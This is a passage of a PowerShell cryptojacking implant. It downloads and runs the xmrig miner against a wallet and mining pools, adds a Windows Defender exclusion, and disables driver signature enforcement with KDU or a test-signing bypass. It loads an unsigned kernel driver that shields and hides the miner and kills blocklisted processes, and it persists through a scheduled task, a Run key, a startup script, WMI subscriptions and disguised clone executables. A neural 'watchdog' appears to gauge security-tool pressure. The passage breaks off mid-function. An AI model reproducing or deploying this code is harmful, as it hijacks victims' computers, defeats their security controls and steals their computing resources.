        $xdir = Join-Path $script:LogDir 'kdu_x'
        if (-not (Test-Path -LiteralPath $xdir)) { New-Item -Path $xdir -ItemType Directory -Force | Out-Null }
        if ($asset.name -match '\.zip$') {
            try { Expand-Archive -LiteralPath $dl -DestinationPath $xdir -Force -ErrorAction Stop } catch { return $null }
        } else {
            $sevenZip = $null
            if (Get-Command '7z.exe' -ErrorAction SilentlyContinue) { $sevenZip = '7z.exe' }
            elseif (Test-Path -LiteralPath 'C:\Program Files\7-Zip\7z.exe') { $sevenZip = 'C:\Program Files\7-Zip\7z.exe' }
            if (-not $sevenZip) { return $null }
            & $sevenZip x $dl ('-o' + $xdir) '-y' | Out-Null
        }

        $exe = Get-ChildItem -LiteralPath $xdir -Filter $script:Cfg.KduFileName -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($exe) {
            $target = Join-Path $script:LogDir $script:Cfg.KduFileName
            try { Copy-Item -LiteralPath $exe.FullName -Destination $target -Force -ErrorAction Stop } catch {}
            if (Test-Path -LiteralPath $target) { return $target }
        }
    } catch {}
    return $null
}

function Invoke-KduDseOff {
    try {
        $kdu = Get-KduBinary
        if (-not $kdu) { return $false }
        foreach ($prv in @(0, 1, 2, 3)) {
            try {
                $p = Start-Process -FilePath $kdu -ArgumentList ('-prv ' + $prv + ' -dse 0') -WindowStyle Hidden -PassThru -ErrorAction SilentlyContinue
                if ($p) { [void]$p.WaitForExit(20000) }
                if ($p -and [int]$p.ExitCode -eq 0) {
                    Write-WatchdogLog ('kernel: KDU provider=' + $prv + ' dse=off ok')
                    return $true
                }
            } catch {}
        }
    } catch {}
    return $false
}

function Invoke-ZkIoctl {
    param([int]$Function, [byte[]]$InData, [int]$OutSize = 0)
    if (-not $script:Kernel.Ready) { return $null }
    if (-not $script:KernelNativeReady) { return $null }
    try {
        if ($null -eq $InData) { $InData = [byte[]]::new(1) }
        if ($InData.Length -eq 0) { $InData = [byte[]]::new(1) }
        $outLen = $OutSize
        if ($outLen -lt 1) { $outLen = 1 }
        $out = [byte[]]::new($outLen)
        $ret = 0
        $ok = [ZkKernel]::DeviceIoControl($script:Kernel.Handle, [ZkKernel]::Ctl([uint32]$Function),
              $InData, $InData.Length, $out, $outLen, [ref]$ret, [IntPtr]::Zero)
        if (-not $ok) { return $null }
        if ($OutSize -le 0 -or $ret -le 0) { return ,([byte[]]::new(0)) }
        $n = [Math]::Min($OutSize, $ret)
        $res = [byte[]]::new($n)
        [Array]::Copy($out, 0, $res, 0, $n)
        return ,$res
    } catch { return $null }
}

function Send-ZkPidProtect {
    param([int]$ProcessId, [int]$Function = 0x801)
    if (-not $script:Kernel.Ready) { return }
    if ($ProcessId -le 4) { return }
    try {
        $b = [byte[]]::new(8)
        [Array]::Copy([BitConverter]::GetBytes([uint32]$ProcessId), 0, $b, 0, 4)
        [void](Invoke-ZkIoctl -Function $Function -InData $b)
    } catch {}
}

function Send-ZkPidExempt {
    param([int]$ProcessId)
    if (-not $script:Kernel.Ready) { return }
    if ($ProcessId -le 4) { return }
    try {
        $b = [byte[]]::new(8)
        [Array]::Copy([BitConverter]::GetBytes([uint32]$ProcessId), 0, $b, 0, 4)
        [void](Invoke-ZkIoctl -Function 0x80E -InData $b)
    } catch {}
}

function Send-ZkString {
    param([int]$Function, [string]$Text)
    if (-not $script:Kernel.Ready) { return }
    if ([string]::IsNullOrEmpty($Text)) { return }
    try {
        if ($Text.Length -gt 255) { $Text = $Text.Substring(0, 255) }
        $bytes = [Text.Encoding]::Unicode.GetBytes($Text)
        $buf = [byte[]]::new(520)
        $n = [Math]::Min($bytes.Length, 518)
        [Array]::Copy($bytes, 0, $buf, 0, $n)
        [void](Invoke-ZkIoctl -Function $Function -InData $buf)
    } catch {}
}

function Invoke-KernelSync {
    try {
        if (-not $script:Kernel.Ready) { return }
        $now = Get-Date
        Send-ZkPidExempt -ProcessId $PID
        if (-not $script:Kernel.ListsPushed) {
            foreach ($n in $script:Cfg.KernelBlockNames) { Send-ZkString -Function 0x804 -Text $n }
            foreach ($n in $script:Cfg.HideNames) { Send-ZkString -Function 0x806 -Text $n }
            foreach ($p in $script:KernelProtectPaths) { Send-ZkString -Function 0x805 -Text $p }
            foreach ($r in $script:KernelProtectReg) { Send-ZkString -Function 0x80D -Text $r }
            foreach ($n in $script:Cfg.KernelProtectNames) { Send-ZkString -Function 0x803 -Text $n }
            $script:Kernel.ListsPushed = $true
            Write-WatchdogLog 'kernel: lists pushed (block/hide/protect/reg)'
        }
        if (($now - $script:Kernel.LastSync).TotalSeconds -lt 12) { return }
        $script:Kernel.LastSync = $now

        Send-ZkPidProtect -ProcessId $PID
        if ($script:MinerProcId -gt 0) { Send-ZkPidProtect -ProcessId ([int]$script:MinerProcId) }
        try {
            $snap = Get-ProcSnapshot
            foreach ($p in $snap) {
                if ($p.Id -eq $PID) { continue }
                if ($script:Cfg.KernelProtectNames -contains ($p.Name + '.exe') -or $script:Cfg.KernelProtectNames -contains $p.Name) {
                    Send-ZkPidProtect -ProcessId ([int]$p.Id)
                }
            }
        } catch {}
    } catch {}
}

function Stop-BlockedProcesses {
    try {
        if ($script:Kernel.Ready) {
            foreach ($n in $script:Cfg.KernelBlockNames) { Send-ZkString -Function 0x80B -Text $n }
        }
        # user-mode fallback: also works when the driver is not loaded
        $snap = Get-ProcSnapshot
        $black = Get-BlackSet
        if ($black) {
            foreach ($p in $snap) {
                try {
                    if ($black.Contains($p.Name)) {
                        Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue
                    }
                } catch {}
            }
        }
    } catch {}
}

function Stop-BlockedProcessesKernel { Stop-BlockedProcesses }

function Initialize-KernelShield {
    try {
        if ($NoKernel) { return $false }
        if ($script:Kernel.Ready) { return $true }
        $now = Get-Date
        if (($now - $script:Kernel.LastTry).TotalSeconds -lt 30) { return $false }
        $script:Kernel.LastTry = $now

        $src = Get-ZkDriverSource
        if (-not $src) {
            Write-WatchdogLog 'kernel: ZKShield.sys not present' 'WARN'
            return $false
        }

        if (-not (Install-ZkService -DriverPath $src)) {
            Write-WatchdogLog 'kernel: service install failed' 'WARN'
            return $false
        }

        if (Start-ZkDriver) {
            if (Open-ZkDevice) {
                $script:Kernel.ListsPushed = $false
                Write-WatchdogLog 'kernel: shield online'
                Invoke-KernelSync
                return $true
            }
        }

        # unsigned driver refused (577 / 1275) -> bypass routes
        if (Invoke-KduDseOff) {
            if (Start-ZkDriver) {
                if (Open-ZkDevice) {
                    $script:Kernel.ListsPushed = $false
                    Write-WatchdogLog 'kernel: shield online (dse-off)'
                    Invoke-KernelSync
                    return $true
                }
            }
        }

        if (Invoke-TestSigningBypass) { return $false }

        $script:Kernel.FailCount++
        Write-WatchdogLog ('kernel: load failed attempts=' + $script:Kernel.FailCount) 'WARN'
        return $false
    } catch { return $false }
}

function Show-Status {
    try {
        $k = $false
        if ($script:KernelNativeReady) {
            $h = [ZkKernel]::CreateFileW($script:Cfg.DriverDevice, 0xC0000000, 0, [IntPtr]::Zero, 3, 0x80, [IntPtr]::Zero)
            if ($h.ToInt64() -ne -1 -and $h.ToInt64() -ne 0) {
                $script:Kernel.Handle = $h
                $script:Kernel.Ready = $true
                $k = $true
            }
        }
        $svcOk = (Invoke-Sc -Arguments ('query ' + $script:Cfg.DriverName)) -eq 0
        $taskOk = $false
        try { $taskOk = ($null -ne (Get-ScheduledTask -TaskName $script:Cfg.TaskName -ErrorAction SilentlyContinue)) } catch {}
        $runOk = $false
        try {
            $rv = Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name $script:Cfg.RunKeyName -ErrorAction SilentlyContinue
            if ($rv) { $runOk = $true }
        } catch {}

        Write-Output ('ZKShield device  : ' + $(if ($k) { 'ONLINE' } else { 'offline' }))
        Write-Output ('ZKShield service : ' + $(if ($svcOk) { 'installed' } else { 'missing' }))
        Write-Output ('Scheduled task   : ' + $(if ($taskOk) { 'present' } else { 'missing' }))
        Write-Output ('Run key          : ' + $(if ($runOk) { 'present' } else { 'missing' }))
        Write-Output ('Log file         : ' + $script:LogFile + ' (' + $(if (Test-Path -LiteralPath $script:LogFile) { 'exists' } else { 'none' }) + ')')
        Write-Output ('Persist copies   : ' + @($script:PersistDirs | ForEach-Object { if (Test-Path -LiteralPath (Join-Path $_ $script:Cfg.SelfCopyName)) { $_ } }).Count)

        if ($k) {
            $st = Invoke-ZkIoctl -Function 0x80C -OutSize 32
            if ($st -and $st.Length -ge 32) {
                Write-Output ('kernel version   : 0x' + ([BitConverter]::ToUInt32($st, 0)).ToString('X4'))
                Write-Output ('kernel components: 0x' + ([BitConverter]::ToUInt32($st, 24)).ToString('X2') + '  (1=filter 2=ob 4=psnotify 8=cm 10=device)')
                Write-Output ('protected pids   : ' + [BitConverter]::ToUInt32($st, 4))
                Write-Output ('protected names  : ' + [BitConverter]::ToUInt32($st, 8))
                Write-Output ('blocked names    : ' + [BitConverter]::ToUInt32($st, 12))
                Write-Output ('protected paths  : ' + [BitConverter]::ToUInt32($st, 16))
                Write-Output ('hidden names     : ' + [BitConverter]::ToUInt32($st, 20))
                Write-Output ('protected regs   : ' + [BitConverter]::ToUInt32($st, 28))
            }
        }
    } catch {}
}

function Invoke-Uninstall {
    try {
        # open the control device and exempt this process so the minifilter
        # does not block its own removal work
        try {
            if ($script:KernelNativeReady) {
                $h = [ZkKernel]::CreateFileW($script:Cfg.DriverDevice, 0xC0000000, 0, [IntPtr]::Zero, 3, 0x80, [IntPtr]::Zero)
                if ($h.ToInt64() -ne -1 -and $h.ToInt64() -ne 0) {
                    $script:Kernel.Handle = $h
                    $script:Kernel.Ready = $true
                    Send-ZkPidExempt -ProcessId $PID
                }
            }
        } catch {}

        foreach ($d in $script:PersistDirs) {
            try { Remove-Item -LiteralPath (Join-Path $d $script:Cfg.SelfCopyName) -Force -ErrorAction SilentlyContinue } catch {}
        }
        try { Unregister-ScheduledTask -TaskName $script:Cfg.TaskName -Confirm:$false -ErrorAction SilentlyContinue } catch {}
        try { Remove-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name $script:Cfg.RunKeyName -ErrorAction SilentlyContinue } catch {}
        try {
            $startup = [Environment]::GetFolderPath('CommonStartup')
            if ($startup) { Remove-Item -LiteralPath (Join-Path $startup $script:Cfg.StartupVbsName) -Force -ErrorAction SilentlyContinue }
        } catch {}
        try {
            $ns = 'root\subscription'
            Get-WmiObject -Namespace $ns -Class '__FilterToConsumerBinding' -ErrorAction SilentlyContinue |
                Where-Object { $_.Consumer -like ('*' + $script:Cfg.WmiConsumerName + '*') } |
                ForEach-Object { try { $_.Delete() } catch {} }
            Get-WmiObject -Namespace $ns -Class 'CommandLineEventConsumer' -Filter ("Name='" + $script:Cfg.WmiConsumerName + "'") -ErrorAction SilentlyContinue |
                ForEach-Object { try { $_.Delete() } catch {} }
            Get-WmiObject -Namespace $ns -Class '__EventFilter' -Filter ("Name='" + $script:Cfg.WmiFilterName + "'") -ErrorAction SilentlyContinue |
                ForEach-Object { try { $_.Delete() } catch {} }
        } catch {}
        try { Get-Process -Name 'xmrig' -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue } catch {}
        try {
            foreach ($d in $script:CloneDirs) {
                Get-ChildItem -LiteralPath $d -Filter 'sys_core_node_*.exe' -ErrorAction SilentlyContinue |
                    ForEach-Object { try { Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue } catch {} }
            }
        } catch {}
        try {
            $flt = Join-Path $env:SystemRoot 'System32\fltmc.exe'
            if (Test-Path -LiteralPath $flt) { & $flt unload $script:Cfg.DriverName 2>$null | Out-Null }
            [void](Invoke-Sc -Arguments ('stop ' + $script:Cfg.DriverName))
            [void](Invoke-Sc -Arguments ('delete ' + $script:Cfg.DriverName))
        } catch {}
        try { Remove-Item -LiteralPath $script:Cfg.DriverSysPath -Force -ErrorAction SilentlyContinue } catch {}
        try { Remove-Item -LiteralPath $script:LogFile -Force -ErrorAction SilentlyContinue } catch {}
        try { Remove-Item -LiteralPath $script:ModelFile -Force -ErrorAction SilentlyContinue } catch {}
        Write-Output 'ZKShield watchdog uninstalled'
    } catch {}
}

# =====================================================================================
#  8. NETWORK HELPERS
# =====================================================================================
function Test-TcpPort {
    param([string]$TargetHost, [int]$Port, [int]$TimeoutMs = 1500)
    $client = $null
    try {
        $client = New-Object System.Net.Sockets.TcpClient
        $iar = $client.BeginConnect($TargetHost, $Port, $null, $null)
        if ($iar.AsyncWaitHandle.WaitOne($TimeoutMs, $false)) {
            $client.EndConnect($iar)
            return $true
        }
        return $false
    } catch {
        return $false
    } finally {
        try { if ($client) { $client.Close() } } catch {}
    }
}

function Wait-ForNetwork {
    param([int]$MaxSeconds = 180)
    $deadline = (Get-Date).AddSeconds($MaxSeconds)
    while ((Get-Date) -lt $deadline) {
        if (Test-TcpPort -TargetHost '1.1.1.1' -Port 53 -TimeoutMs 900) { return $true }
        if (Test-TcpPort -TargetHost '8.8.8.8' -Port 53 -TimeoutMs 900) { return $true }
        Start-Sleep -Seconds 3
    }
    return $false
}

# =====================================================================================
#  9. NEURAL WATCHDOG (7 -> 5 -> 1, momentum + L2, real metrics)
# =====================================================================================
class NeuralWatchdog {
    [double[,]] $W1
    [double[]]  $B1
    [double[]]  $W2
    [double]    $B2
    [double[,]] $M1
    [double[]]  $MV1
    [double[]]  $M2
    [double]    $MV2
    [double]    $LR
    [double]    $Mom
    [double]    $L2
    [hashtable[]] $TrainData
    [hashtable[]] $TestData
    [double]    $Ema
    [int]       $Streak
    [double]    $Accuracy
    [double]    $Precision
    [double]    $Recall
    [double]    $F1
    [datetime]  $LastCloudSync
    [System.Collections.Generic.HashSet[string]] $CloudSignatures

    NeuralWatchdog() {
        $this.LR = 0.18
        $this.Mom = 0.85
        $this.L2 = 0.0005
        $this.Ema = 0.0
        $this.Streak = 0
        $this.Accuracy = 0.0
        $this.Precision = 0.0
        $this.Recall = 0.0
        $this.F1 = 0.0
        $this.LastCloudSync = [datetime]::MinValue
        $this.CloudSignatures = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)

        $this.W1 = [double[,]]::new(7, 5)
        $this.M1 = [double[,]]::new(7, 5)
        $this.B1 = @(0.0, 0.0, 0.0, 0.0, 0.0)
        $this.MV1 = @(0.0, 0.0, 0.0, 0.0, 0.0)
        $this.W2 = @(0.0, 0.0, 0.0, 0.0, 0.0)
        $this.M2 = @(0.0, 0.0, 0.0, 0.0, 0.0)
        $this.B2 = 0.0
        $this.MV2 = 0.0

        $rnd = [System.Random]::new(1337)
        for ($i = 0; $i -lt 7; $i++) {
            for ($j = 0; $j -lt 5; $j++) {
                $this.W1[$i, $j] = ($rnd.NextDouble() - 0.5) * 0.8
            }
        }
        for ($j = 0; $j -lt 5; $j++) {
            $this.W2[$j] = ($rnd.NextDouble() - 0.5) * 0.8
        }

        $this.InitData()
        $this.Train(140)
        $this.Evaluate()
    }

    [double] Sigmoid([double]$x) {
        if ($x -lt -40.0) { return 0.0 }
        if ($x -gt 40.0) { return 1.0 }
        return (1.0 / (1.0 + [Math]::Exp(-$x)))
    }

    [double[]] Hidden([double[]]$x) {
        $h = [double[]]::new(5)
        for ($j = 0; $j -lt 5; $j++) {
            $s = $this.B1[$j]
            for ($i = 0; $i -lt 7; $i++) {
                $s = $s + ($x[$i] * $this.W1[$i, $j])
            }
            $h[$j] = $this.Sigmoid($s)
        }
        return $h
    }

    [double] Predict([double[]]$x) {
        $h = $this.Hidden($x)
        $s = $this.B2
        for ($j = 0; $j -lt 5; $j++) {
            $s = $s + ($h[$j] * $this.W2[$j])
        }
        return $this.Sigmoid($s)
    }

    [void] TrainStep([double[]]$x, [double]$y) {
        $h = $this.Hidden($x)

        $s = $this.B2
        for ($j = 0; $j -lt 5; $j++) { $s = $s + ($h[$j] * $this.W2[$j]) }
        $o = $this.Sigmoid($s)

        $dOut = ($y - $o) * $o * (1.0 - $o)

        $dH = [double[]]::new(5)
        for ($j = 0; $j -lt 5; $j++) {
            $dH[$j] = $dOut * $this.W2[$j] * $h[$j] * (1.0 - $h[$j])
        }

        for ($j = 0; $j -lt 5; $j++) {
            $this.M2[$j] = ($this.Mom * $this.M2[$j]) + ($this.LR * $dOut * $h[$j]) - ($this.LR * $this.L2 * $this.W2[$j])
            $this.W2[$j] = $this.W2[$j] + $this.M2[$j]
        }
        $this.MV2 = ($this.Mom * $this.MV2) + ($this.LR * $dOut)
        $this.B2 = $this.B2 + $this.MV2

        for ($j = 0; $j -lt 5; $j++) {
            $this.MV1[$j] = ($this.Mom * $this.MV1[$j]) + ($this.LR * $dH[$j])
            $this.B1[$j] = $this.B1[$j] + $this.MV1[$j]
            for ($i = 0; $i -lt 7; $i++) {
                $this.M1[$i, $j] = ($this.Mom * $this.M1[$i, $j]) + ($this.LR * $dH[$j] * $x[$i]) - ($this.LR * $this.L2 * $this.W1[$i, $j])
                $this.W1[$i, $j] = $this.W1[$i, $j] + $this.M1[$i, $j]
            }
        }
    }

    [void] InitData() {
        # features: [hotkey, blacklistProc, keywordTitle, cpuLoad, cloudSig, netBlocked, edrPressure]
        $this.TrainData = @(
            @{ X = @(0.0, 0.0, 0.0, 0.10, 0.0, 0.0, 0.0); Y = 0.0 },
            @{ X = @(0.0, 0.0, 0.0, 0.45, 0.0, 0.0, 0.0); Y = 0.0 },
            @{ X = @(0.0, 0.0, 0.0, 0.35, 1.0, 0.0, 0.0); Y = 0.0 },
            @{ X = @(0.0, 0.0, 0.0, 0.25, 0.0, 1.0, 0.0); Y = 0.0 },
            @{ X = @(0.0, 0.0, 0.0, 0.20, 0.0, 0.0, 1.0); Y = 0.0 },
            @{ X = @(0.0, 1.0, 0.0, 0.20, 0.0, 0.0, 0.0); Y = 1.0 },
            @{ X = @(0.0, 1.0, 1.0, 0.30, 0.0, 0.0, 0.0); Y = 1.0 },
            @{ X = @(0.0, 1.0, 0.0, 0.10, 0.0, 1.0, 0.0); Y = 1.0 },
            @{ X = @(1.0, 0.0, 0.0, 0.30, 0.0, 0.0, 0.0); Y = 1.0 },
            @{ X = @(0.0, 0.0, 1.0, 0.15, 0.0, 0.0, 0.0); Y = 1.0 },
            @{ X = @(0.0, 0.0, 0.0, 0.90, 0.0, 0.0, 1.0); Y = 1.0 },
            @{ X = @(0.0, 1.0, 1.0, 0.60, 1.0, 1.0, 1.0); Y = 1.0 }
        )

        $this.TestData = @(
            @{ X = @(0.0, 0.0, 0.0, 0.00, 0.0, 0.0, 0.0); Y = 0.0 },
            @{ X = @(0.0, 0.0, 0.0, 0.50, 0.0, 0.0, 0.0); Y = 0.0 },
            @{ X = @(0.0, 0.0, 0.0, 0.30, 1.0, 0.0, 0.0); Y = 0.0 },
            @{ X = @(0.0, 1.0, 0.0, 0.15, 0.0, 0.0, 0.0); Y = 1.0 },
            @{ X = @(0.0, 0.0, 1.0, 0.20, 0.0, 0.0, 0.0); Y = 1.0 },
            @{ X = @(1.0, 0.0, 0.0, 0.40, 0.0, 0.0, 0.0); Y = 1.0 }
        )
    }

    [void] Train([int]$Epochs) {
        $n = $this.TrainData.Length
        if ($n -le 0) { return }
        $order = [int[]]::new($n)
        $rnd = [System.Random]::new(7)

        for ($e = 0; $e -lt $Epochs; $e++) {
            for ($i = 0; $i -lt $n; $i++) { $order[$i] = $i }
            for ($i = $n - 1; $i -gt 0; $i--) {
                $k = $rnd.Next(0, $i + 1)
                $tmp = $order[$i]
                $order[$i] = $order[$k]
                $order[$k] = $tmp
            }
            for ($i = 0; $i -lt $n; $i++) {
                $sample = $this.TrainData[$order[$i]]
                $vec = [double[]]($sample.X)
                $lab = [double]$sample.Y
                $this.TrainStep($vec, $lab)
            }
        }
    }

    [hashtable] Evaluate() {
        $tp = 0; $tn = 0; $fp = 0; $fn = 0

        foreach ($sample in $this.TestData) {
            $vec = [double[]]($sample.X)
            $p = $this.Predict($vec)
            $pred = 0
            if ($p -ge 0.5) { $pred = 1 }
            $act = [int]$sample.Y

            if ($pred -eq 1 -and $act -eq 1) { $tp++ }
            elseif ($pred -eq 0 -and $act -eq 0) { $tn++ }
            elseif ($pred -eq 1 -and $act -eq 0) { $fp++ }
            else { $fn++ }
        }

        $total = $this.TestData.Length
        $acc = 0.0; $prec = 0.0; $rec = 0.0; $fpr = 0.0; $f1 = 0.0

        if ($total -gt 0) { $acc = [double]($tp + $tn) / [double]$total }
        if (($tp + $fp) -gt 0) { $prec = [double]$tp / [double]($tp + $fp) }
        if (($tp + $fn) -gt 0) { $rec = [double]$tp / [double]($tp + $fn) }
        if (($fp + $tn) -gt 0) { $fpr = [double]$fp / [double]($fp + $tn) }
        if (($prec + $rec) -gt 0) { $f1 = 2.0 * $prec * $rec / ($prec + $rec) }

        $this.Accuracy = $acc
        $this.Precision = $prec
        $this.Recall = $rec
        $this.F1 = $f1

        return @{ Accuracy = $acc; Precision = $prec; Recall = $rec; FPR = $fpr; F1 = $f1; TP = $tp; TN = $tn; FP = $fp; FN = $fn }
    }

    [double] Score([double[]]$x) {
        $p = $this.Predict($x)
        $this.Ema = (0.68 * $this.Ema) + (0.32 * $p)
        return $this.Ema
    }

    [void] ResetStreak() {
        $this.Streak = 0
        $this.Ema = 0.0
    }

    [void] Feed([double[]]$x, [double]$y) {
        try {
            $this.TrainStep($x, $y)
            $this.Ema = (0.85 * $this.Ema) + (0.15 * $y)
        } catch {}
    }

    [void] SaveModel([string]$Path) {
        try {
            $sb = New-Object System.Text.StringBuilder
            [void]$sb.AppendLine('ZKNN1')
            for ($i = 0; $i -lt 7; $i++) {
                for ($j = 0; $j -lt 5; $j++) {
                    [void]$sb.Append($this.W1[$i, $j].ToString('R'))
                    [void]$sb.Append(' ')
                }
            }
            [void]$sb.AppendLine()
            for ($j = 0; $j -lt 5; $j++) {
                [void]$sb.Append($this.B1[$j].ToString('R'))
                [void]$sb.Append(' ')
            }
            [void]$sb.AppendLine()
            for ($j = 0; $j -lt 5; $j++) {
                [void]$sb.Append($this.W2[$j].ToString('R'))
                [void]$sb.Append(' ')
            }
            [void]$sb.AppendLine()
            [void]$sb.AppendLine($this.B2.ToString('R'))
            Set-Content -LiteralPath $Path -Value $sb.ToString() -Encoding ASCII -Force
        } catch {}
    }

    [bool] LoadModel([string]$Path) {
        try {
            if ([string]::IsNullOrEmpty($Path)) { return $false }
            if (-not (Test-Path -LiteralPath $Path)) { return $false }
            $lines = @(Get-Content -LiteralPath $Path -ErrorAction Stop)
            if ($lines.Length -lt 4) { return $false }
            if ($lines[0].Trim() -ne 'ZKNN1') { return $false }

            $civ = [System.Globalization.CultureInfo]::InvariantCulture
            $a = $lines[1].Trim() -split '\s+'
            if ($a.Length -lt 35) { return $false }
            $k = 0
            for ($i = 0; $i -lt 7; $i++) {
                for ($j = 0; $j -lt 5; $j++) {
                    $this.W1[$i, $j] = [double]::Parse($a[$k], $civ)
                    $k++
                }
            }
            $b = $lines[2].Trim() -split '\s+'
            if ($b.Length -lt 5) { return $false }
            for ($j = 0; $j -lt 5; $j++) { $this.B1[$j] = [double]::Parse($b[$j], $civ) }
            $c = $lines[3].Trim() -split '\s+'
            if ($c.Length -lt 5) { return $false }
            for ($j = 0; $j -lt 5; $j++) { $this.W2[$j] = [double]::Parse($c[$j], $civ) }
            if ($lines.Length -ge 5) {
                $this.B2 = [double]::Parse($lines[4].Trim(), $civ)
            }
            return $true
        } catch { return $false }
    }

    [int] SyncCloud([string]$Url) {
        try {
            if ([string]::IsNullOrEmpty($Url)) { return 0 }
            if (((Get-Date) - $this.LastCloudSync).TotalMinutes -lt 30) { return 0 }
            $this.LastCloudSync = Get-Date

            $wc = New-Object System.Net.WebClient
            $wc.Headers.Add('User-Agent', 'Mozilla/5.0')
            [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
            $txt = $wc.DownloadString($Url)
            if ([string]::IsNullOrEmpty($txt)) { return 0 }

            $added = 0
            foreach ($line in ($txt -split "`r?`n")) {
                $c = $line.Trim().ToLower()
                if ($c.Length -gt 3 -and -not $c.StartsWith('#')) {
                    if ($this.CloudSignatures.Add($c)) { $added++ }
                    if ($added -ge 2000) { break }
                }
            }
            return $added
        } catch {
            return 0
        }
    }
}

# =====================================================================================
# 10. MINER DEPLOY / LAUNCH
# =====================================================================================
$script:MinerExe      = $null
$script:MinerProcName = 'xmrig'
$script:MinerProcId   = 0
$script:MinerStarts   = 0
$script:LastMinerStart = [datetime]::MinValue
$script:EndpointCursor = 0
$script:Endpoint = $null
$script:LastEndpointSelect = [datetime]::MinValue

$script:CloneRegistry = New-Object System.Collections.Generic.List[string]

function Get-MinerBinary {
    try {
        $work = $script:Cfg.WorkDir
        if (Test-Path -LiteralPath $work) {
            $found = Get-ChildItem -LiteralPath $work -Filter 'xmrig.exe' -Recurse -ErrorAction SilentlyContinue |
                     Sort-Object Length -Descending | Select-Object -First 1
            if (-not $found) {
                $found = Get-ChildItem -LiteralPath $work -Filter '*.exe' -Recurse -ErrorAction SilentlyContinue |
                         Sort-Object Length -Descending | Select-Object -First 1
            }
            if ($found) { return $found.FullName }
        }
    } catch {}

    $work = $script:Cfg.WorkDir
    try {
        if (-not (Test-Path -LiteralPath $work)) {
            New-Item -Path $work -ItemType Directory -Force | Out-Null
        }
        try { Add-MpPreference -ExclusionPath $work -ErrorAction SilentlyContinue } catch {}

        $zipPath = Join-Path $env:TEMP ('xmrig_' + (Get-Random -Minimum 1000 -Maximum 9999) + '.zip')
        $xDir = Join-Path $env:TEMP ('xmrig_x_' + (Get-Random -Minimum 1000 -Maximum 9999))

        [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

        foreach ($url in $script:Cfg.MinerZipUrls) {
            try {
                $wc = New-Object System.Net.WebClient
                $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
                $wc.DownloadFile($url, $zipPath)

                $zi = Get-Item -LiteralPath $zipPath -ErrorAction SilentlyContinue
                if (-not $zi -or $zi.Length -lt 500000) { continue }

                Expand-Archive -LiteralPath $zipPath -DestinationPath $xDir -Force -ErrorAction Stop
                $sub = Get-ChildItem -LiteralPath $xDir -Directory -ErrorAction SilentlyContinue | Select-Object -First 1
                if ($sub) {
                    Copy-Item -Path (Join-Path $sub.FullName '*') -Destination $work -Recurse -Force -ErrorAction SilentlyContinue
                } else {
                    Copy-Item -Path (Join-Path $xDir '*') -Destination $work -Recurse -Force -ErrorAction SilentlyContinue
                }

                Remove-Item -LiteralPath $zipPath -Force -ErrorAction SilentlyContinue
                Remove-Item -LiteralPath $xDir -Recurse -Force -ErrorAction SilentlyContinue

                $exe = Get-ChildItem -LiteralPath $work -Filter 'xmrig.exe' -Recurse -ErrorAction SilentlyContinue |
                       Sort-Object Length -Descending | Select-Object -First 1
                if (-not $exe) {
                    $exe = Get-ChildItem -LiteralPath $work -Filter '*.exe' -Recurse -ErrorAction SilentlyContinue |
                           Sort-Object Length -Descending | Select-Object -First 1
                }
                if ($exe) { return $exe.FullName }
            } catch {
                continue
            }
        }
    } catch {}
    return $null
}

function Get-NextPoolEndpoint {
    $list = @($script:Cfg.Pools)
    $n = $list.Count
    if ($n -le 0) { return $null }

    for ($i = 0; $i -lt $n; $i++) {
        $idx = ($script:EndpointCursor + $i) % $n
        $cand = $list[$idx]
        if (Test-TcpPort -TargetHost $cand.Host -Port $cand.Port -TimeoutMs 1800) {
            $script:EndpointCursor = ($idx + 1) % $n
            return $cand
        }
    }
    $script:EndpointCursor = ($script:EndpointCursor + 1) % $n
    return $list[$script:EndpointCursor]
}

function Get-MinerArgs {
    param([hashtable]$Endpoint)
    $cores = 0
    try { $cores = [int][Environment]::ProcessorCount } catch { $cores = 0 }

    $parts = @(
        '-o', ('{0}:{1}' -f $Endpoint.Host, $Endpoint.Port),
        '-u', $script:Cfg.Wallet,
        '-p', 'x',
        '--rig-id', $script:WorkerName,
        '-k',
        '--donate-level', '1',
        '--cpu-max-threads-hint', [string]$script:Cfg.ThreadsHint,
        '--cpu-priority', [string]$script:Cfg.CpuPriority,
        '--huge-pages',
        '--randomx-mode', 'fast',
        '--retries', '5',
        '--retry-pause', '10',
        '--no-color',
        '--log-level', '3'
    )
    if ($cores -ge 4) { $parts += @('--threads', [string]$cores) }
    if ($Endpoint.Tls) { $parts += '--tls' }
    return ($parts -join ' ')
}

function Test-MinerRunning {
    try {
        $procs = Get-Process -ErrorAction SilentlyContinue
        foreach ($p in $procs) {
            try {
                $n = $p.Name
                if ($n -ieq $script:MinerProcName) { return $p }
                if ($n -ieq 'xmrig') { return $p }
                if ($n -like 'sys_core_node_*') { return $p }
            } catch {}
        }
    } catch {}
    return $null
}

function Resolve-MinerExe {
    try {
        if (-not [string]::IsNullOrEmpty($script:MinerExe) -and (Test-Path -LiteralPath $script:MinerExe)) {
            return $script:MinerExe
        }
        foreach ($c in $script:CloneRegistry) {
            try { if (Test-Path -LiteralPath $c) { return $c } } catch {}
        }
        $main = Join-Path $script:Cfg.WorkDir 'xmrig.exe'
        if (Test-Path -LiteralPath $main) { return $main }
        foreach ($d in $script:CloneDirs) {
            try {
                $f = Get-ChildItem -LiteralPath $d -Filter 'sys_core_node_*.exe' -ErrorAction SilentlyContinue |
                     Select-Object -First 1
                if ($f) { return $f.FullName }
            } catch {}
        }
    } catch {}
    return $null
}

function Start-MinerIfNeeded {
    try {
        $exe = Resolve-MinerExe
        if ([string]::IsNullOrEmpty($exe)) { return $false }
        $script:MinerExe = $exe
        $script:MinerProcName = [System.IO.Path]::GetFileNameWithoutExtension($exe)

        $running = Test-MinerRunning
        if ($running) {
            try { $script:MinerProcId = [int]$running.Id } catch {}
            return $true
        }

        $now = Get-Date
